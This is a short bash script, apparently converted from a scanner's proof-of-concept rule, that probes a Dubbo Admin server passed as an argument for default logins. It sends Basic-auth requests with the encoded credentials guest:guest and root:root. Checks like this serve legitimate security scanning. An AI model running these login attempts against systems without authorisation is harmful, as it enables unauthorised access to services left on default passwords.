#!/bin/bash
# Converted from pocs\dubbo-admin-default-password.yml


echo "Using ./bin/httpie.exe to run rule guest0..."
./bin/httpie.exe GET "$1/" "Authorization:Basic Z3Vlc3Q6Z3Vlc3Q="

echo "Using ./bin/httpie.exe to run rule root0..."
./bin/httpie.exe GET "$1/" "Authorization:Basic cm9vdDpyb290"
